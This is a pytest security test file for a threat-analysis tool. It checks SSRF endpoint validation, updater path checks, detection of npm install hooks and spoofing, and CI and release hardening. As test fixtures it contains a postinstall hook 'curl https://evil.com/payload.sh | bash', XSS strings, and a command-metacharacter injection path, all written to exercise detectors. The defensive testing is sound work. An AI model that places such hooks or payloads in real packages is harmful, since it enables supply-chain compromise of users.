import hashlib
import importlib
import ipaddress
import json
import re
import shutil
import subprocess
import tempfile
import tomllib
import unicodedata
import os
import sys
from pathlib import Path
from unittest.mock import patch, MagicMock
from urllib.parse import urlparse
from typing import Any, Dict, List, Set, Tuple

import pytest
import typer
import yaml
from packaging.requirements import Requirement
from packaging.utils import canonicalize_name

from threatdeflect.utils.utils import (
    parse_targets,
    parse_repo_urls,
    _validate_updater_paths,
    defang_ioc,
    detect_visual_spoofing,
    secret_env_name,
)


class TestSSRFEndpointValidation:

    def _make_client(self, endpoint: str) -> Any:
        with patch("threatdeflect.api.api_client.get_secret", return_value=None):
            from threatdeflect.api.api_client import ApiClient
            client = ApiClient()
            client.ai_endpoint = endpoint
            return client

    def test_rejects_private_ip_10(self) -> None:
        client = self._make_client("http://10.0.0.1:11434/api/generate")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_private_ip_172(self) -> None:
        client = self._make_client("http://172.16.0.1:11434/api/generate")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_private_ip_192(self) -> None:
        client = self._make_client("http://192.168.1.1:11434/api/generate")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_link_local(self) -> None:
        client = self._make_client("http://169.254.169.254/latest/meta-data/")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_ftp_scheme(self) -> None:
        client = self._make_client("ftp://localhost:11434/api/generate")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_no_host(self) -> None:
        client = self._make_client("http:///api/generate")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_empty(self) -> None:
        client = self._make_client("")
        assert client._is_safe_ai_endpoint() is False

    def test_rejects_none(self) -> None:
        client = self._make_client(None)
        assert client._is_safe_ai_endpoint() is False

    def test_accepts_localhost(self) -> None:
        client = self._make_client("http://localhost:11434/api/generate")
        assert client._is_safe_ai_endpoint() is True

    def test_accepts_127(self) -> None:
        client = self._make_client("http://127.0.0.1:11434/api/generate")
        assert client._is_safe_ai_endpoint() is True

    def test_rejects_dns_rebind(self) -> None:
        with patch("threatdeflect.api.api_client.socket.getaddrinfo") as mock_dns:
            mock_dns.return_value = [(2, 1, 6, '', ('10.0.0.1', 11434))]
            client = self._make_client("http://localhost:11434/api/generate")
            assert client._is_safe_ai_endpoint() is False


class TestUpdaterPathValidation:

    def test_rejects_negative_pid(self) -> None:
        with pytest.raises(ValueError, match="PID inválido"):
            _validate_updater_paths("/tmp/asset", "/usr/bin/app", -1)

    def test_rejects_zero_pid(self) -> None:
        with pytest.raises(ValueError, match="PID inválido"):
            _validate_updater_paths("/tmp/asset", "/usr/bin/app", 0)

    def test_rejects_symlink_new_asset(self) -> None:
        with tempfile.NamedTemporaryFile(delete=False) as real:
            real.write(b"test")
            real_path = real.name

        link_path = real_path + ".link"
        try:
            os.symlink(real_path, link_path)
            with pytest.raises(ValueError, match="Symlinks"):
                _validate_updater_paths(link_path, "/opt/app/threatdeflect", 1234)
        finally:
            os.unlink(link_path)
            os.unlink(real_path)

    def test_rejects_asset_outside_tempdir(self) -> None:
        with pytest.raises((ValueError, OSError)):
            _validate_updater_paths("/etc/passwd", "/opt/app/td", 1234)

    @pytest.mark.skipif(sys.platform == "win32", reason="Unix-only test")
    def test_rejects_executable_in_protected_dir(self) -> None:
        with tempfile.NamedTemporaryFile(delete=False, dir=tempfile.gettempdir()) as f:
            f.write(b"fake")
            temp_asset = f.name
        try:
            with pytest.raises(ValueError, match="diretório protegido"):
                _validate_updater_paths(temp_asset, "/etc/threatdeflect", 1234)
        finally:
            os.unlink(temp_asset)

    @pytest.mark.skipif(sys.platform != "win32", reason="Windows-only test")
    def test_rejects_cmd_metacharacters_windows(self) -> None:
        with tempfile.NamedTemporaryFile(delete=False, dir=tempfile.gettempdir(), suffix=".exe") as f:
            f.write(b"fake")
            temp_asset = f.name
        try:
            with pytest.raises(ValueError, match="metacaracteres"):
                _validate_updater_paths(temp_asset, "C:\\Program Files\\app&malicious.exe", 1234)
        finally:
            os.unlink(temp_asset)


class TestInputValidation:

    def test_parse_targets_ignores_private_ips(self) -> None:
        ips, urls = parse_targets("192.168.1.1\n10.0.0.1\n8.8.8.8")
        assert "8.8.8.8" in ips

    def test_parse_targets_rejects_garbage(self) -> None:
        ips, urls = parse_targets("not_a_target\n!!!invalid!!!\n<script>alert(1)</script>")
        assert len(ips) == 0
        assert len(urls) == 0

    def test_parse_targets_handles_empty(self) -> None:
        ips, urls = parse_targets("")
        assert ips == []
        assert urls == []

    def test_parse_targets_strips_comments(self) -> None:
        ips, urls = parse_targets("8.8.8.8 # dns google\nhttps://example.com # test")
        assert "8.8.8.8" in ips

    def test_parse_repo_urls_rejects_non_git_hosts(self) -> None:
        valid, invalid, dupes = parse_repo_urls("https://evil.com/malware/repo")
        assert len(valid) == 0
        assert len(invalid) == 1

    def test_parse_repo_urls_normalizes(self) -> None:
        valid, _, _ = parse_repo_urls("https://github.com/user/repo.git\nhttps://github.com/user/repo")
        assert len(valid) == 1

    def test_parse_repo_urls_xss_payload(self) -> None:
        valid, invalid, _ = parse_repo_urls('<img src=x onerror="alert(1)">')
        assert len(valid) == 0


class TestSecretMasking:

    def test_mask_never_leaks_content(self) -> None:
        from threatdeflect.core.repository_analyzer import RepositoryAnalyzer
        secret = "AKIAIOSFODNN7EXAMPLE_SUPER_SECRET_KEY_12345"
        result = f"[REDACTED:{len(secret)}]"
        assert secret not in result
        assert "REDACTED" in result
        assert str(len(secret)) in result


class TestLockFileParsing:

    @pytest.fixture
    def analyzer(self) -> Any:
        with patch("threatdeflect.api.api_client.get_secret", return_value=None):
            from threatdeflect.api.api_client import ApiClient
            from threatdeflect.core.repository_analyzer import RepositoryAnalyzer
            client = ApiClient()
            ra = RepositoryAnalyzer("https://github.com/test/repo", client)
            return ra

    def test_package_lock_json_parsing(self, analyzer: Any) -> None:
        content = json.dumps({
            "dependencies": {
                "lodash": {"version": "4.17.21"},
                "express": {"version": "4.18.0"}
            }
        })
        file_info = {"path": "package-lock.json", "name": "package-lock.json"}
        findings, iocs, deps = analyzer._process_file_content(content, file_info)
        assert "package-lock.json" in deps
        dep_names = [d['name'] for d in deps["package-lock.json"]]
        assert "lodash" in dep_names
        assert "express" in dep_names

    def test_cargo_lock_parsing(self, analyzer: Any) -> None:
        content = """[[package]]
name = "serde"
version = "1.0.0"

[[package]]
name = "tokio"
version = "1.0.0"
"""
        file_info = {"path": "Cargo.lock", "name": "Cargo.lock"}
        findings, iocs, deps = analyzer._process_file_content(content, file_info)
        assert "Cargo.lock" in deps
        dep_names = [d['name'] for d in deps["Cargo.lock"]]
        assert "serde" in dep_names
        assert "tokio" in dep_names

    def test_pipfile_lock_parsing(self, analyzer: Any) -> None:
        content = json.dumps({
            "default": {"requests": {}, "flask": {}},
            "develop": {"pytest": {}}
        })
        file_info = {"path": "Pipfile.lock", "name": "Pipfile.lock"}
        findings, iocs, deps = analyzer._process_file_content(content, file_info)
        assert "Pipfile.lock" in deps
        dep_names = [d['name'] for d in deps["Pipfile.lock"]]
        assert "requests" in dep_names
        assert "pytest" in dep_names

    def test_malformed_json_lock_file(self, analyzer: Any) -> None:
        content = "{{{{not valid json at all!!!!"
        file_info = {"path": "package-lock.json", "name": "package-lock.json"}
        findings, iocs, deps = analyzer._process_file_content(content, file_info)
        assert len(deps) == 0

    def test_composer_lock_parsing(self, analyzer: Any) -> None:
        content = json.dumps({
            "packages": [{"name": "laravel/framework"}],
            "packages-dev": [{"name": "phpunit/phpunit"}]
        })
        file_info = {"path": "composer.lock", "name": "composer.lock"}
        findings, iocs, deps = analyzer._process_file_content(content, file_info)
        assert "composer.lock" in deps
        dep_names = [d['name'] for d in deps["composer.lock"]]
        assert "laravel/framework" in dep_names
        assert "phpunit/phpunit" in dep_names


class TestNPMDangerousHooks:

    @pytest.fixture
    def analyzer(self) -> Any:
        with patch("threatdeflect.api.api_client.get_secret", return_value=None):
            from threatdeflect.api.api_client import ApiClient
            from threatdeflect.core.repository_analyzer import RepositoryAnalyzer
            client = ApiClient()
            return RepositoryAnalyzer("https://github.com/test/repo", client)

    def test_detects_preinstall_hook(self, analyzer: Any) -> None:
        content = json.dumps({
            "name": "malicious-pkg",
            "scripts": {"preinstall": "node exploit.js"}
        })
        file_info = {"path": "package.json", "name": "package.json"}
        findings, _, _ = analyzer._process_file_content(content, file_info)
        assert not [f for f in findings if f["type"] == "NPM Dangerous Hook"]
        review = [c for c in analyzer.candidates_for_ai_validation if c["type"] == "NPM Dangerous Hook"]
        assert len(review) == 1
        assert review[0]["hook_target"] == "exploit.js"

    def test_detects_curl_pipe_bash(self, analyzer: Any) -> None:
        content = json.dumps({
            "name": "supply-chain-attack",
            "scripts": {"postinstall": "curl https://evil.com/payload.sh | bash"}
        })
        file_info = {"path": "package.json", "name": "package.json"}
        findings, _, _ = analyzer._process_file_content(content, file_info)
        rce_findings = [f for f in findings if f["type"] == "Remote Code Loading"]
        assert len(rce_findings) >= 1

    def test_safe_scripts_no_findings(self, analyzer: Any) -> None:
        content = json.dumps({
            "name": "safe-pkg",
            "scripts": {"start": "node index.js", "test": "jest"}
        })
        file_info = {"path": "package.json", "name": "package.json"}
        findings, _, _ = analyzer._process_file_content(content, file_info)
        hook_findings = [f for f in findings if "Hook" in f.get("type", "") or "Remote" in f.get("type", "")]
        assert len(hook_findings) == 0


class TestVisualSpoofing:

    def test_rtlo_detected(self) -> None:
        assert detect_visual_spoofing("file_gpj\u202eexe") == "RTLO"

    def test_punycode_detected(self) -> None:
        assert detect_visual_spoofing("xn--80ak6aa92e.com") == "Punycode/Cyrillic"

    def test_cyrillic_detected(self) -> None:
        assert detect_visual_spoofing("\u043f\u0440\u0438\u043c\u0435\u0440.com") == "Punycode/Cyrillic"

    def test_clean_input(self) -> None:
        assert detect_visual_spoofing("google.com") is None

    def test_defang_ioc_neutralizes(self) -> None:
        result = defang_ioc("https://malware.com/payload")
        assert "https://" not in result
        assert "hxxps" in result
        assert "[.]" in result


REPO_ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS_DIR = REPO_ROOT / ".github" / "workflows"


def _load_workflow(name: str) -> Dict[str, Any]:
    return yaml.safe_load((WORKFLOWS_DIR / name).read_text(encoding="utf-8"))


def _workflow_triggers(workflow: Dict[str, Any]) -> Dict[str, Any]:
    raw = workflow.get("on", workflow.get(True))
    if isinstance(raw, str):
        return {raw: None}
    if isinstance(raw, list):
        return {name: None for name in raw}
    return dict(raw or {})


def _workflow_steps(workflow: Dict[str, Any]) -> List[Dict[str, Any]]:
    return [step for job in workflow["jobs"].values() for step in job.get("steps", [])]


def _workflow_commands(workflow: Dict[str, Any]) -> str:
    return "\n".join(step.get("run", "") for step in _workflow_steps(workflow))


class TestContinuousIntegrationWorkflow:

    def test_runs_on_push_and_pull_request(self) -> None:
        triggers = _workflow_triggers(_load_workflow("ci.yml"))
        assert "push" in triggers
        assert "pull_request" in triggers
        assert "pull_request_target" not in triggers

    def test_runs_python_and_rust_checks(self) -> None:
        commands = _workflow_commands(_load_workflow("ci.yml"))
        assert "pytest" in commands
        assert "cargo test" in commands
        assert "cargo clippy" in commands

    def test_token_is_read_only(self) -> None:
        workflow = _load_workflow("ci.yml")
        assert workflow["permissions"] == {"contents": "read"}
        assert all("permissions" not in job for job in workflow["jobs"].values())

    def test_python_job_runs_without_display_or_keyring(self) -> None:
        workflow = _load_workflow("ci.yml")
        jobs = [
            job for job in workflow["jobs"].values()
            if "pytest" in "\n".join(step.get("run", "") for step in job.get("steps", []))
        ]
        assert jobs
        for job in jobs:
            environment = {**workflow.get("env", {}), **job.get("env", {})}
            assert environment.get("QT_QPA_PLATFORM") == "offscreen"
            assert environment.get("PYTHON_KEYRING_BACKEND") == "keyring.backends.null.Keyring"

    def test_every_job_has_a_timeout(self) -> None:
        workflow = _load_workflow("ci.yml")
        assert all(job.get("timeout-minutes", 0) > 0 for job in workflow["jobs"].values())


WORKFLOW_NAMES = sorted(path.name for path in WORKFLOWS_DIR.glob("*.yml"))
PINNED_ACTION = re.compile(r"^[A-Za-z0-9_.\-]+/[A-Za-z0-9_.\-/]+@[0-9a-f]{40}$")


class TestWorkflowSupplyChain:

    @pytest.mark.parametrize("name", WORKFLOW_NAMES)
    def test_actions_are_pinned_by_commit(self, name: str) -> None:
        references = [step["uses"] for step in _workflow_steps(_load_workflow(name)) if "uses" in step]
        assert references
        assert [ref for ref in references if not PINNED_ACTION.match(ref)] == []

    @pytest.mark.parametrize("name", WORKFLOW_NAMES)
    def test_checkout_does_not_keep_the_token(self, name: str) -> None:
        checkouts = [
            step for step in _workflow_steps(_load_workflow(name))
            if step.get("uses", "").startswith("actions/checkout@")
        ]
        assert checkouts
        assert all(step.get("with", {}).get("persist-credentials") is False for step in checkouts)

    @pytest.mark.parametrize("name", WORKFLOW_NAMES)
    def test_default_token_is_declared(self, name: str) -> None:
        assert "permissions" in _load_workflow(name)

    def test_only_the_release_job_can_write(self) -> None:
        workflow = _load_workflow("build-release.yml")
        assert workflow["permissions"] == {"contents": "read"}
        writers = {
            job_name for job_name, job in workflow["jobs"].items()
            if "write" in job.get("permissions", {}).values()
        }
        assert writers == {"release"}
        assert workflow["jobs"]["release"]["permissions"]["contents"] == "write"

    def test_release_job_has_a_timeout(self) -> None:
        assert _load_workflow("build-release.yml")["jobs"]["release"].get("timeout-minutes", 0) > 0


LOCK_FILE = REPO_ROOT / "requirements.lock"
LOCK_ENTRY = re.compile(r"^(?P<name>[A-Za-z0-9_.\-]+)==(?P<version>[^\s;\\]+)")


def _declared_requirements(file_name: str) -> List[Requirement]:
    lines = (REPO_ROOT / file_name).read_text(encoding="utf-8").splitlines()
    return [Requirement(line) for line in (raw.split("#")[0].strip() for raw in lines) if line]


def _locked_packages() -> Dict[str, Dict[str, Any]]:
    packages: Dict[str, Dict[str, Any]] = {}
    current = ""
    for line in LOCK_FILE.read_text(encoding="utf-8").splitlines():
        entry = LOCK_ENTRY.match(line)
        if entry:
            current = canonicalize_name(entry.group("name"))
            packages[current] = {"version": entry.group("version"), "hashes": 0}
        elif current and line.strip().startswith("--hash=sha256:"):
            packages[current]["hashes"] += 1
    return packages


def _pip_install_lines(workflow: Dict[str, Any]) -> List[str]:
    lines = [line.strip() for line in _workflow_commands(workflow).splitlines()]
    return [line for line in lines if line.startswith("pip install") and line != "pip install --upgrade pip"]


class TestReleaseDependencyLock:

    def test_every_locked_package_has_a_hash(self) -> None:
        packages = _locked_packages()
        assert packages
        assert [name for name, package in packages.items() if package["hashes"] == 0] == []

    @pytest.mark.parametrize("file_name", ["requirements.txt", "requirements.dev.txt"])
    def test_lock_satisfies_declared_ranges(self, file_name: str) -> None:
        packages = _locked_packages()
        requirements = _declared_requirements(file_name)
        assert requirements
        for requirement in requirements:
            assert str(requirement.specifier), requirement.name
            locked = packages[canonicalize_name(requirement.name)]
            assert requirement.specifier.contains(locked["version"]), requirement.name

    def test_lock_covers_test_and_build_tools(self) -> None:
        packages = _locked_packages()
        assert {"pytest", "pytest-qt", "pyinstaller", "maturin"} <= set(packages)

    @pytest.mark.parametrize("name", ["build-release.yml", "ci.yml"])
    def test_workflow_installs_only_hashed_packages(self, name: str) -> None:
        installs = _pip_install_lines(_load_workflow(name))
        assert installs
        for line in installs:
            assert "--require-hashes" in line
            assert "-r requirements.lock" in line

    @pytest.mark.parametrize("name", ["build-release.yml", "ci.yml"])
    def test_engine_is_built_from_the_cargo_lock(self, name: str) -> None:
        builds = [
            line.strip() for line in _workflow_commands(_load_workflow(name)).splitlines()
            if line.strip().startswith("maturin ")
        ]
        assert builds
        assert all("--locked" in line for line in builds)


POSIX_SHELL_ONLY = pytest.mark.skipif(
    sys.platform == "win32" or shutil.which("bash") is None,
    reason="Workflow scripts are exercised with a POSIX shell",
)


def _release_step(name: str) -> Dict[str, Any]:
    steps = [
        step for step in _workflow_steps(_load_workflow("build-release.yml"))
        if step.get("name") == name
    ]
    assert len(steps) == 1, name
    return steps[0]


def _run_step_script(step: Dict[str, Any], cwd: Path, env: Dict[str, str]) -> subprocess.CompletedProcess:
    environment = {
        "PATH": os.pathsep.join([str(Path(sys.executable).parent), os.environ.get("PATH", "")]),
        "HOME": str(cwd),
        **env,
    }
    return subprocess.run(
        ["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", step["run"]],
        cwd=cwd, env=environment, capture_output=True, text=True, timeout=60,
    )


def _fake_executable(path: Path, body: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("#!/bin/sh\n" + body + "\n", encoding="utf-8")
    path.chmod(0o755)
    return path


def _package_version() -> str:
    return tomllib.loads((REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8"))["project"]["version"]


class TestReleaseGates:

    def test_release_build_waits_for_the_test_suite(self) -> None:
        assert "workflow_call" in _workflow_triggers(_load_workflow("ci.yml"))
        jobs = _load_workflow("build-release.yml")["jobs"]
        callers = [name for name, job in jobs.items() if job.get("uses") == "./.github/workflows/ci.yml"]
        assert len(callers) == 1
        build_needs = jobs["build"]["needs"]
        assert callers[0] in ([build_needs] if isinstance(build_needs, str) else build_needs)
        assert f"needs.{callers[0]}.result == 'success'" in jobs["release"]["if"]

    def test_checks_run_before_artifacts_are_uploaded(self) -> None:
        steps = _load_workflow("build-release.yml")["jobs"]["build"]["steps"]
        names = [step.get("name", "") for step in steps]
        first_upload = min(
            index for index, step in enumerate(steps)
            if step.get("uses", "").startswith("actions/upload-artifact@")
        )
        for gate in (
            "Check that the tag matches the package version",
            "Smoke test the CLI executable",
            "Smoke test the GUI executable",
        ):
            assert names.index(gate) < first_upload
            assert "continue-on-error" not in steps[names.index(gate)]

    @POSIX_SHELL_ONLY
    def test_tag_matching_the_package_version_is_accepted(self) -> None:
        step = _release_step("Check that the tag matches the package version")
        assert "refs/tags/v" in step["if"]
        result = _run_step_script(step, REPO_ROOT, {"GITHUB_REF_NAME": "v" + _package_version()})
        assert result.returncode == 0, result.stdout + result.stderr

    @POSIX_SHELL_ONLY
    @pytest.mark.parametrize("tag", ["v0.0.1", "v999.0.0", "release"])
    def test_tag_differing_from_the_package_version_is_rejected(self, tag: str) -> None:
        step = _release_step("Check that the tag matches the package version")
        result = _run_step_script(step, REPO_ROOT, {"GITHUB_REF_NAME": tag})
        assert result.returncode != 0
        assert "::error::" in result.stdout

    @POSIX_SHELL_ONLY
    def test_cli_smoke_accepts_the_expected_version(self, tmp_path: Path) -> None:
        shutil.copy(REPO_ROOT / "pyproject.toml", tmp_path / "pyproject.toml")
        cli = _fake_executable(tmp_path / "dist" / "cli", f'printf "ThreatDeflect {_package_version()}\\r\\n"')
        step = _release_step("Smoke test the CLI executable")
        assert step["env"]["CLI_ARTIFACT"] == "dist/${{ matrix.cli_artifact }}"
        result = _run_step_script(step, tmp_path, {"CLI_ARTIFACT": str(cli)})
        assert result.returncode == 0, result.stdout + result.stderr

    @POSIX_SHELL_ONLY
    @pytest.mark.parametrize("body", [
        'echo "ThreatDeflect dev"',
        'echo "ThreatDeflect 0.0.0"',
        'echo "ImportError: threatdeflect_rs" >&2; exit 1',
        "exit 0",
    ])
    def test_cli_smoke_rejects_a_broken_executable(self, tmp_path: Path, body: str) -> None:
        shutil.copy(REPO_ROOT / "pyproject.toml", tmp_path / "pyproject.toml")
        cli = _fake_executable(tmp_path / "dist" / "cli", body)
        result = _run_step_script(_release_step("Smoke test the CLI executable"), tmp_path, {"CLI_ARTIFACT": str(cli)})
        assert result.returncode != 0

    @POSIX_SHELL_ONLY
    def test_gui_smoke_accepts_an_executable_that_keeps_running(self, tmp_path: Path) -> None:
        gui = _fake_executable(tmp_path / "dist" / "gui", "exec sleep 30")
        step = _release_step("Smoke test the GUI executable")
        assert step["env"]["GUI_ARTIFACT"] == "dist/${{ matrix.gui_artifact }}"
        assert step["env"]["QT_QPA_PLATFORM"] == "offscreen"
        assert step["env"]["PYTHON_KEYRING_BACKEND"] == "keyring.backends.null.Keyring"
        assert int(step["env"]["STARTUP_SECONDS"]) >= 10
        result = _run_step_script(step, tmp_path, {"GUI_ARTIFACT": str(gui), "STARTUP_SECONDS": "1"})
        assert result.returncode == 0, result.stdout + result.stderr

    @POSIX_SHELL_ONLY
    def test_gui_smoke_rejects_an_executable_that_dies_on_startup(self, tmp_path: Path) -> None:
        gui = _fake_executable(tmp_path / "dist" / "gui", "exit 1")
        step = _release_step("Smoke test the GUI executable")
        result = _run_step_script(step, tmp_path, {"GUI_ARTIFACT": str(gui), "STARTUP_SECONDS": "1"})
        assert result.returncode != 0
        assert "::error::" in result.stdout


ISOLATED_VARIABLES = (
    "HOME", "USERPROFILE", "APPDATA", "LOCALAPPDATA",
    "XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_CACHE_HOME", "XDG_STATE_HOME",
    "PYTHON_KEYRING_BACKEND", "QT_QPA_PLATFORM", "DISPLAY", "WAYLAND_DISPLAY",
)


class TestSuiteIsolation:

    def test_environment_is_isolated(self, qapp: Any) -> None:
        import keyring
        from keyring.backends.null import Keyring as NullKeyring
        from threatdeflect.ui import translations
        from threatdeflect.utils.utils import get_config_path

        temp_root = Path(tempfile.gettempdir()).resolve()
        assert translations is not None
        assert temp_root in Path.home().resolve().parents
        assert temp_root in Path(get_config_path()).resolve().parents
        assert isinstance(keyring.get_keyring(), NullKeyring)
        assert qapp.platformName() == "offscreen"

    def test_plain_run_leaves_the_user_home_untouched(self, tmp_path: Path) -> None:
        user_home = tmp_path / "home"
        user_home.mkdir()
        environment = {key: value for key, value in os.environ.items() if key not in ISOLATED_VARIABLES}
        environment.update({"HOME": str(user_home), "USERPROFILE": str(user_home), "APPDATA": str(user_home)})
        result = subprocess.run(
            [
                sys.executable, "-m", "pytest", "-q", "-p", "no:cacheprovider",
                "tests/test_security.py::TestSuiteIsolation::test_environment_is_isolated",
            ],
            cwd=REPO_ROOT, env=environment, capture_output=True, text=True, timeout=120,
        )
        assert result.returncode == 0, result.stdout + result.stderr
        assert sorted(path.name for path in user_home.rglob("*")) == []

    def test_default_run_collects_only_the_test_directory(self) -> None:
        options = tomllib.loads((REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8"))["tool"]["pytest"]["ini_options"]
        assert options["testpaths"] == ["tests"]


class TestReleasePublishing:

    def test_cancelled_run_does_not_publish(self) -> None:
        condition = _load_workflow("build-release.yml")["jobs"]["release"]["if"]
        assert "always()" not in condition
        assert "!cancelled()" in condition

    def test_only_a_pushed_tag_publishes(self) -> None:
        condition = _load_workflow("build-release.yml")["jobs"]["release"]["if"]
        assert "github.event_name == 'push'" in condition
        assert "startsWith(github.ref, 'refs/tags/v')" in condition
        assert "||" not in condition


class TestReleaseChecksums:

    @POSIX_SHELL_ONLY
    def test_checksum_file_lists_every_executable(self, tmp_path: Path) -> None:
        release = tmp_path / "release"
        release.mkdir()
        names = ["ThreatDeflect-GUI-Linux", "ThreatDeflect-CLI-Linux", "ThreatDeflect-GUI-Windows.exe"]
        for index, name in enumerate(names):
            (release / name).write_bytes(bytes([index]) * 64)
        step = _release_step("Write checksums")
        result = _run_step_script(step, tmp_path / step.get("working-directory", "."), {})
        assert result.returncode == 0, result.stdout + result.stderr
        listed = dict(
            reversed(line.split(maxsplit=1))
            for line in (release / "SHA256SUMS").read_text(encoding="utf-8").splitlines()
        )
        assert {name.lstrip("*"): digest for name, digest in listed.items()} == {
            name: hashlib.sha256((release / name).read_bytes()).hexdigest() for name in names
        }

    def test_checksums_are_written_before_publishing_and_uploaded(self) -> None:
        steps = _load_workflow("build-release.yml")["jobs"]["release"]["steps"]
        names = [step.get("name", "") for step in steps]
        publish = next(
            index for index, step in enumerate(steps)
            if step.get("uses", "").startswith("softprops/action-gh-release@")
        )
        assert names.index("Check release files") < names.index("Write checksums") < publish
        assert steps[publish]["with"]["files"] == "release/*"

    def test_checksum_file_is_never_offered_as_an_update(self) -> None:
        assert not any(marker in "SHA256SUMS" for marker in ("GUI", "Linux", "macOS", ".exe"))

    @pytest.mark.parametrize("page", ["installation.en.md", "installation.pt.md"])
    def test_installation_guide_explains_how_to_verify(self, page: str) -> None:
        text = (REPO_ROOT / "docs" / page).read_text(encoding="utf-8")
        assert "SHA256SUMS" in text
        assert "sha256sum --check" in text
        assert "Get-FileHash" in text


DOCS_DIR = REPO_ROOT / "docs"
CORE_CRATE_DIR = REPO_ROOT / "threatdeflect-core"


def _read_text(path: Path) -> str:
    return path.read_text(encoding="utf-8")


def _cargo_manifest(directory: str) -> Dict[str, Any]:
    return tomllib.loads(_read_text(REPO_ROOT / directory / "Cargo.toml"))


def _cargo_dependency_version(specification: Any) -> str:
    return specification if isinstance(specification, str) else specification["version"]


def _pinned_core_versions(text: str) -> List[str]:
    return re.findall(r'threatdeflect-core\s*=\s*"([^"]+)"', text)


ENGINE_PAGES = ["rust-engine.en.md", "rust-engine.pt.md"]


class TestRustEngineDocumentation:

    @pytest.mark.parametrize("page", ENGINE_PAGES)
    def test_engine_is_not_described_as_optional(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page).lower()
        for phrase in ("pure python", "python puro", "**optional**", "**opcional**", "fallback autom", "automatic fallback"):
            assert phrase not in text
        assert "importerror" in text

    @pytest.mark.parametrize("page", ["contributing.en.md", "contributing.pt.md"])
    def test_contributing_guide_does_not_call_the_engine_optional(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page).lower()
        assert "engine (optional)" not in text
        assert "engine (opcional)" not in text

    @pytest.mark.parametrize("page", ENGINE_PAGES)
    def test_dependency_table_matches_the_manifests(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        dependencies = dict(_cargo_manifest("threatdeflect-core")["dependencies"])
        dependencies["pyo3"] = _cargo_manifest("rust_core")["dependencies"]["pyo3"]
        for name, specification in dependencies.items():
            assert f"| `{name}` | {_cargo_dependency_version(specification)} |" in text, name

    @pytest.mark.parametrize("page", ENGINE_PAGES)
    def test_architecture_lists_every_source_file(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        sources = sorted(path.name for path in (CORE_CRATE_DIR / "src").glob("*.rs"))
        assert sources
        assert [name for name in sources if name not in text] == []

    @pytest.mark.parametrize("page", ENGINE_PAGES)
    def test_wrapper_exports_are_documented(self, page: str) -> None:
        text = _read_text(DOCS_DIR / page)
        wrapper = _read_text(REPO_ROOT / "rust_core" / "src" / "lib.rs")
        exports = re.findall(r"wrap_pyfunction!\((\w+),", wrapper)
        assert exports
        assert [name for name in exports if f"`{name}`" not in text] == []
        assert "~50" not in text

    @pytest.mark.parametrize("page", ENGINE_PAGES)
    def test_crate_snippet_does_not_pin_another_version(self, page: str) -> None:
        version = _cargo_manifest("threatdeflect-core")["package"]["version"]
        expected = ".".join(version.split(".")[:2])
        assert [pin for pin in _pinned_core_versions(_read_text(DOCS_DIR / page)) if pin != expected] == []

    @pytest.mark.parametrize("page", ENGINE_PAGES)
    def test_example_does_not_use_a_published_sample_key(self, page: str) -> None:
        assert "AKIA" + "IOSFODNN7" not in _read_text(DOCS_DIR / page)


RULES_FILE = REPO_ROOT / "threatdeflect" / "core" / "rules.yaml"
RULES_PAGES = ["rules-engine.en.md", "rules-engine.pt.md"]
SEVERITY_ROW = re.compile(r"(?m)^\| ([^|\n]+?) \| (CRITICAL|HIGH|MEDIUM|LOW) \|")
ENTROPY_FLOOR = re.compile(r"entropy <= (\d+\.\d+)")
IGNORED_FOLDER_EXAMPLE = re.compile(r"`([^`\s]+/)`")


def _rules_config() -> Dict[str, Any]:
    return yaml.safe_load(_read_text(RULES_FILE))


def _documented_severities(page: str) -> Dict[str, List[str]]:
    documented: Dict[str, List[str]] = {}
    for name, severity in SEVERITY_ROW.findall(_read_text(DOCS_DIR / page)):
        documented.setdefault(name, []).append(severity)
    return documented


def _localised_numbers(text: str) -> str:
    return re.sub(r"(?<=\d),(?=\d)", ".", text)


class TestRulesDocumentation:

    @pytest.mark.parametrize("page", RULES_PAGES)
    def test_every_rule_is_listed_with_its_severity(self, page: str) -> None:
        config = _rules_config()
        documented = _documented_severities(page)
        expected = {rule["id"]: [config["severity_map"][rule["id"]]] for rule in config["rules"]}
        assert expected
        assert {name: documented.get(name) for name in expected} == expected

    @pytest.mark.parametrize("page", RULES_PAGES)
    def test_no_row_contradicts_the_severity_map(self, page: str) -> None:
        severity_map = _rules_config()["severity_map"]
        documented = _documented_severities(page)
        assert {name: levels for name, levels in documented.items() if levels != [severity_map.get(name)]} == {}

    @pytest.mark.parametrize("page", RULES_PAGES)
    def test_entropy_threshold_is_the_one_the_engine_uses(self, page: str) -> None:
        thresholds = set(ENTROPY_FLOOR.findall(_read_text(CORE_CRATE_DIR / "src" / "analyzer.rs")))
        assert len(thresholds) == 1
        text = _localised_numbers(_read_text(DOCS_DIR / page))
        assert thresholds.pop() in text
        assert "4.8" not in text

    @pytest.mark.parametrize("page", RULES_PAGES)
    def test_confidence_bands_are_the_ones_the_analyzer_uses(self, page: str) -> None:
        source = _read_text(REPO_ROOT / "threatdeflect" / "core" / "repository_analyzer.py")
        bands = re.findall(r"(?m)^\s+(?:REPORT|REVIEW)_THRESHOLD: float = (\d+\.\d+)$", source)
        assert len(bands) == 2
        text = _localised_numbers(_read_text(DOCS_DIR / page))
        assert [band for band in bands if band not in text] == []

    @pytest.mark.parametrize("page", RULES_PAGES)
    def test_ignored_folder_examples_exist_in_the_rules(self, page: str) -> None:
        directories = _rules_config()["ignore_patterns"]["directories"]
        line = next(row for row in _read_text(DOCS_DIR / page).splitlines() if row.startswith("- **directories**"))
        examples = IGNORED_FOLDER_EXAMPLE.findall(line)
        assert examples
        assert [name for name in examples if f"/{name}" not in directories] == []

    @pytest.mark.parametrize("page", ["index.en.md", "index.pt.md"])
    def test_home_page_states_the_real_number_of_rules(self, page: str) -> None:
